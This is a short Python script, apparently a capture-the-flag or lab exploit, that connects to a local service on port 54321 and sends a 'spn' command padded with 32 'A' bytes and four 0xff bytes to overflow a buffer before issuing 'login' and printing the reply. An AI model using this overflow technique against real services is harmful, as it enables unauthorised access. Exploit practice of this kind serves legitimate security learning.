#!/usr/bin/env python3
import socket
import time

s = socket.socket()
s.settimeout(20)
s.connect(('127.0.0.1', 54321))
time.sleep(1); s.recv(1024)
s.send(b'id test\n'); time.sleep(1); s.recv(1024)
s.send(b'clear\n'); time.sleep(1); s.recv(1024)
s.send(b'spn ' + b'A'*32 + b'\xff\xff\xff\xff' + b'\n'); time.sleep(1); s.recv(1024)
s.send(b'login\n'); time.sleep(5)
full = b''
while True:
    try:
        chunk = s.recv(4096)
        if not chunk: break
        full += chunk
    except: break
print(full.decode(errors='replace'))
s.close()